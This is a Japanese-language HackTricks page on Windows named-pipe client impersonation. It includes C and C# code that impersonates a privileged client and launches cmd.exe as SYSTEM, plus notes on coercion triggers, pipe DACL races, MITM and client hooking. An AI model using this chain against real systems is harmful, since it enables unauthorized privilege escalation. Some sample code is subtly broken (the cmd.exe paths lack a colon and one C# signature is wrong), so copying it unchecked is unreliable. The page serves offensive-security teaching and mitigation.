# <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>名前付きパイプクライアントの偽装

{{#include ../../banners/hacktricks-training.md}}

名前付きパイプのクライアント偽装は、名前付きパイプサーバーのスレッドが、接続してきたクライアントのセキュリティコンテキストを採用できる、ローカルの権限昇格プリミティブです。実際には、SeImpersonatePrivilege を持つコードを実行できる攻撃者は、特権クライアント（例: SYSTEM サービス）を攻撃者が制御するパイプに接続させ、ImpersonateNamedPipeClient を呼び出し、結果のトークンをプライマリトークンに複製して、そのクライアントとしてプロセスを起動します（多くの場合 NT AUTHORITY\SYSTEM）。<sup>[[2]](#references)</sup>

このページでは、基本的な手法に焦点を当てます。SYSTEM を自分のパイプに接続させる、エンドツーエンドのエクスプロイトチェーンについては、以下で参照されている Potato ファミリーのページをご覧ください。

## <span class="translation-source-anchor" id="tldr"></span>要約
- 名前付きパイプを作成します: \\.\pipe\<random> を作成し、接続を待ちます。
- 特権を持つコンポーネント（spooler/DCOM/EFSRPC など）に接続させます。
- パイプから少なくとも1つのメッセージを読み取ってから、ImpersonateNamedPipeClient を呼び出します。
- 現在のスレッドから偽装トークンを開き、DuplicateTokenEx(TokenPrimary) を実行し、CreateProcessWithTokenW/CreateProcessAsUser を使って SYSTEM プロセスを起動します。<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="requirements-and-key-apis"></span>要件と主要な API
- 呼び出し元のプロセス/スレッドで通常必要となる特権:
  - 接続してきたクライアントを正常に偽装し、CreateProcessWithTokenW を使用するには、SeImpersonatePrivilege が必要です。
  - または、SYSTEM を偽装した後に CreateProcessAsUser を使用できます。その場合、SeAssignPrimaryTokenPrivilege と SeIncreaseQuotaPrivilege が必要になることがあります（SYSTEM を偽装している場合は、これらの特権が満たされます）。
- 使用する主要な API:<sup>[[1]](#references)[[4]](#references)</sup>
  - 名前付きパイプの作成 / 名前付きパイプへの接続
  - ReadFile/WriteFile（偽装する前に、少なくとも1つのメッセージを読み取る必要があります）
  - ImpersonateNamedPipeClient と RevertToSelf
  - OpenThreadToken、DuplicateTokenEx(TokenPrimary)
  - CreateProcessWithTokenW または CreateProcessAsUser
- 偽装レベル: ローカルで有効な操作を行うには、クライアントが SecurityImpersonation を許可している必要があります（多くのローカル RPC/名前付きパイプクライアントの既定値）。パイプを開く際に SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION を指定すると、クライアントは偽装レベルを下げることができます。<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="minimal-win32-workflow-c"></span>最小限の Win32 ワークフロー（C）
```c
// Minimal skeleton (no error handling hardening for brevity)
#include <windows.h>
#include <stdio.h>

int main(void) {
    LPCSTR pipe = "\\\\.\\pipe\\evil";
    HANDLE hPipe = CreateNamedPipeA(
        pipe,
        PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT,
        1, 0, 0, 0, NULL);

    if (hPipe == INVALID_HANDLE_VALUE) return 1;

    // Wait for privileged client to connect (see Triggers section)
    if (!ConnectNamedPipe(hPipe, NULL)) return 2;

    // Read at least one message before impersonation
    char buf[4]; DWORD rb = 0; ReadFile(hPipe, buf, sizeof(buf), &rb, NULL);

    // Impersonate the last message sender
    if (!ImpersonateNamedPipeClient(hPipe)) return 3; // ERROR_CANNOT_IMPERSONATE==1368

    // Extract and duplicate the impersonation token into a primary token
    HANDLE impTok = NULL, priTok = NULL;
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &impTok)) return 4;
    if (!DuplicateTokenEx(impTok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &priTok)) return 5;

    // Spawn as the client (often SYSTEM). CreateProcessWithTokenW requires SeImpersonatePrivilege.
    STARTUPINFOW si = { .cb = sizeof(si) }; PROCESS_INFORMATION pi = {0};
    if (!CreateProcessWithTokenW(priTok, LOGON_NETCREDENTIALS_ONLY,
                                 L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                                 0, NULL, NULL, &si, &pi)) {
        // Fallback: CreateProcessAsUser after you already impersonated SYSTEM
        CreateProcessAsUserW(priTok, L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                             NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    }

    RevertToSelf(); // Restore original context
    return 0;
}
```
Notes:
- ImpersonateNamedPipeClient が ERROR_CANNOT_IMPERSONATE (1368) を返す場合は、先にパイプから読み取っていること、およびクライアントが偽装を Identification レベルに制限していないことを確認してください。
- プロセスの作成に適したプライマリトークンを作成するには、SecurityImpersonation と TokenPrimary を指定して DuplicateTokenEx を使用してください。

## <span class="translation-source-anchor" id="net-quick-example"></span>.NET の簡単な例
.NET では、NamedPipeServerStream の RunAsClient を使って偽装できます。偽装したら、スレッドトークンを複製してプロセスを作成します。
```csharp
using System; using System.IO.Pipes; using System.Runtime.InteropServices; using System.Diagnostics;
class P {
  [DllImport("advapi32", SetLastError=true)] static extern bool OpenThreadToken(IntPtr t, uint a, bool o, out IntPtr h);
  [DllImport("advapi32", SetLastError=true)] static extern bool DuplicateTokenEx(IntPtr e, uint a, IntPtr sd, int il, int tt, out IntPtr p);
  [DllImport("advapi32", SetLastError=true, CharSet=CharSet.Unicode)] static extern bool CreateProcessWithTokenW(IntPtr hTok, int f, string app, string cmd, int c, IntPtr env, string cwd, ref ProcessStartInfo si, out Process pi);
  static void Main(){
    using var s = new NamedPipeServerStream("evil", PipeDirection.InOut, 1);
    s.WaitForConnection();
    // Ensure client sent something so the token is available
    s.RunAsClient(() => {
      IntPtr t; if(!OpenThreadToken(Process.GetCurrentProcess().Handle, 0xF01FF, false, out t)) return; // TOKEN_ALL_ACCESS
      IntPtr p; if(!DuplicateTokenEx(t, 0xF01FF, IntPtr.Zero, 2, 1, out p)) return; // SecurityImpersonation, TokenPrimary
      var psi = new ProcessStartInfo("C\\Windows\\System32\\cmd.exe");
      Process pi; CreateProcessWithTokenW(p, 2, null, null, 0, IntPtr.Zero, null, ref psi, out pi);
    });
  }
}
```

## <span class="translation-source-anchor" id="common-triggerscoercions-to-get-system-to-your-pipe"></span>SYSTEM にパイプへ接続させる一般的なトリガー／強制接続手法
次の手法を使うと、特権サービスに名前付きパイプへ接続させ、そのサービスになりすますことができます。
- Print Spooler RPC トリガー（PrintSpoofer）
- DCOM アクティベーション／NTLM リフレクションの亜種（RoguePotato/JuicyPotato[NG]、GodPotato）
- EFSRPC パイプ（EfsPotato/SharpEfsPotato）

詳しい使い方と互換性についてはこちらを参照してください。

-
{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}
-
{{#ref}}
juicypotato.md
{{#endref}}

サービスのトリガーを利用してパイプを作成し、偽装して SYSTEM 権限でプロセスを起動する一連の例については、こちらを参照してください。

-
{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}
-
{{#ref}}
service-triggers.md
{{#endref}}

## <span class="translation-source-anchor" id="named-pipe-ipc-abuse--mitm-acls-first-instance-races-client-hooking"></span>名前付きパイプ IPC の悪用と MITM（ACL、初回インスタンスの競合、クライアントのフック）

特権サービスと低権限プロセスが `\\.\pipe\...` 経由で通信する場合、そのパイプは他の信頼できない IPC 境界と同様に扱ってください。従来型のサーバー側偽装に加え、脆弱なパイプ ACL、安全でない作成フラグ、クライアント側の信頼判断も、ローカル権限昇格の手段になり得ます。<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-candidate-pipes-first"></span>まず候補となるパイプを列挙する
- PowerShell から手早くパイプを一覧表示します。`Get-ChildItem \\.\pipe\`
- Sysinternals の `pipelist64.exe` は、インスタンス数や単一インスタンスのパイプを見つけるのに便利です。
- `SYSTEM` として実行されるサービスが使用する名前を優先してください。特にヘルパー、アップデーター、ランチャー、UI ブローカーが対象です。

### <span class="translation-source-anchor" id="mitm-via-permissive-dacls-and-extra-pipe-instances"></span>緩い DACL と追加のパイプインスタンスを利用した MITM
- 特権サーバーと通信できるプロセスなら、すでにそのプロトコルをファジングし、特権操作を探ることができます。<sup>[[7]](#references)</sup>
- より注目すべきなのは、DACL がパイプオブジェクトに対して `FILE_GENERIC_WRITE`/`GENERIC_WRITE` を許可している場合です。名前付きパイプでは、これに `FILE_CREATE_PIPE_INSTANCE` も暗黙的に含まれます（`FILE_APPEND_DATA` は同じビットを共有します）。そのため、攻撃者は同じ名前で別のサーバーインスタンスを作成できます。
- インスタンスは FIFO 順で割り当てられるため、攻撃者が作成したインスタンスと正規のインスタンスを交互に配置できます。`CreateNamedPipe` で不正なインスタンスを作成し、次に `CreateFile` で同じパイプ名を開いて、正規のクライアントが不正なサーバーインスタンスに接続するのを待ちます。
- 結果として、元のサーバープロセスを乗っ取らなくても、特権 IPC の監視、改変、中継、または同期の乱れを引き起こせます。

### <span class="translation-source-anchor" id="first-instance-race-on-pipe-security-descriptors"></span>パイプのセキュリティ記述子に対する初回インスタンスの競合
- `lpSecurityAttributes` が DACL を定義するのは、パイプ名の最初のインスタンスが作成されるときだけです。<sup>[[4]](#references)[[7]](#references)</sup>
- 特権サービスの起動が遅く、`FILE_FLAG_FIRST_PIPE_INSTANCE` を使っていない場合、攻撃者は緩い DACL で先にパイプ名を作成し、その後サービスに攻撃者が選んだセキュリティコンテキストで追加インスタンスを作成させることができます。
- これによりサービスの起動は競合状態になります。最初のインスタンスを確保し、その後、弱体化した ACL を使って後続のクライアントに接続するか、MITM 攻撃を仕掛けます。
- 防御側にとっての緩和策であり、攻撃側にとって重要な確認ポイントです。`CreateNamedPipe(..., dwOpenMode, ...)`に`FILE_FLAG_FIRST_PIPE_INSTANCE`が含まれているか確認してください。含まれていない場合は、サービスの起動前にパイプを先に作成できるかテストします。

### <span class="translation-source-anchor" id="pidsignature-checks-are-hardening-not-a-boundary"></span>PID／署名の確認は強化策であり、セキュリティ境界ではない
- 製品によっては、接続クライアントの`GetNamedPipeClientProcessId`、プロセスイメージのパス、または Authenticode 署名者を確認してアクセスを制限しようとします。<sup>[[7]](#references)</sup>
- これは正規のクライアントにコードを注入するまでしか役に立ちません。信頼されたプロセス内に入れば、サーバーが期待する PID／イメージ／署名のコンテキストをそのまま引き継げます。
- デスクトップアプリがプロセス分割されている場合、`SYSTEM`サービスを直接攻撃するより、低権限の UI／ヘルパープロセスに計測コードを仕込むほうが簡単なことがよくあります。

### <span class="translation-source-anchor" id="hook-the-client-according-to-its-io-model"></span>I/O モデルに応じてクライアントをフックする
- 同期 I/O：システムコールでバッファが消費される前に`NtWriteFile`をインターセプトし、戻った後に`NtReadFile`を調査／パッチします。<sup>[[7]](#references)</sup>
- オーバーラップ I/O：`NtReadFile`で確認した`OVERLAPPED`／`IoStatusBlock`を保存し、`GetOverlappedResult`の完了後、または該当する待機が完了した後にバッファを調査します。
- 完了ポート：`GetQueuedCompletionStatus`は`NtRemoveIoCompletion`に到達します。返された`ApcContext`は、元の読み取りで使われた`OVERLAPPED`に結び付いており、データが格納されたバッファを見つけるための適切な手掛かりになります。
- 完了ルーチン（`ReadFileEx`）：完了コールバックは APC として呼び出されます。返されたデータを改ざんしたり、偽の応答を注入したりする場合は、実際の完了ルーチンをフックします。独自に注入する場合は、引数を1つ取る`QueueUserAPC`ディスパッチャーを使い、ルーチンが期待する3つの引数を再構成します。<sup>[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="tooling-notes"></span>ツールに関する補足
- [pipetap](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/)は、注入したヘルパー DLL を介して名前付きパイプのトラフィックを中継し、Burp のような編集／再送ワークフローを提供します。<sup>[[6]](#references)</sup>
- [thats_no_pipe](https://github.com/synacktiv/thats_no_pipe)は Frida ベースのアプローチを採用し、`NtReadFile`／`NtWriteFile`と前述の非同期処理／完了処理の手掛かりをフックして、WebSocket を利用した編集ワークフローにトラフィックを転送することに重点を置いています。<sup>[[7]](#references)[[8]](#references)</sup>

```bash
pip install pipetap
```

```python
import pipetap
client = pipetap.Client(("127.0.0.1", 47001))
client.write(b"OP\x00\x01...")
```

### <span class="translation-source-anchor" id="operational-considerations"></span>運用上の考慮事項
- 名前付きパイプは低遅延です。バッファの編集に時間をかけすぎると、堅牢性の低いサービスがデッドロックすることがあります。<sup>[[7]](#references)</sup>
- オーバーラップ I/O／完了ポート／APC 駆動のクライアントには、単純な`ReadFile`／`WriteFile`の迂回とは異なるフックが必要です。
- 信頼されたクライアントへのコード注入は目立ちやすく、通常はエクスプロイト開発、プロトコル解析、またはローカルラボでのファジングに限って使うのが最適です。

## <span class="translation-source-anchor" id="troubleshooting-and-gotchas"></span>トラブルシューティングと注意点
- ImpersonateNamedPipeClient を呼び出す前に、パイプから少なくとも1つのメッセージを読み取る必要があります。そうしないと ERROR_CANNOT_IMPERSONATE (1368) が発生します。<sup>[[1]](#references)</sup>
- クライアントが SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION を指定して接続した場合、サーバーは完全な偽装を行えません。GetTokenInformation(TokenImpersonationLevel) でトークンの偽装レベルを確認してください。<sup>[[3]](#references)</sup>
- CreateProcessWithTokenW を呼び出す側には SeImpersonatePrivilege が必要です。ERROR_PRIVILEGE_NOT_HELD (1314) で失敗する場合は、SYSTEM への偽装が完了した後に CreateProcessAsUser を使ってください。
- パイプを強化する場合は、そのセキュリティ記述子で対象サービスの接続を許可してください。既定では、\\.\pipe 配下のパイプへのアクセスはサーバーの DACL に従います。<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Windows: ImpersonateNamedPipeClient のドキュメント](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient)
- [2] [ired.team: Windows 名前付きパイプによる権限昇格](https://ired.team/offensive-security/privilege-escalation/windows-namedpipes-privilege-escalation)
- [3] [Microsoft: 名前付きパイプのセキュリティとアクセス権](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-security-and-access-rights)
- [4] [Microsoft: CreateNamedPipe 関数](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createnamedpipea)
- [5] [Microsoft: 完了ルーチンを使用する名前付きパイプサーバー](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-server-using-completion-routines)
- [6] [pipetap – Windows 名前付きパイプのプロキシツール](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/)
- [7] [Synacktiv: Windows 名前付きパイプのフック](https://www.synacktiv.com/en/publications/hooking-windows-named-pipes.html)
- [8] [Synacktiv: パイプではありません](https://github.com/synacktiv/thats_no_pipe)

{{#include ../../banners/hacktricks-training.md}}
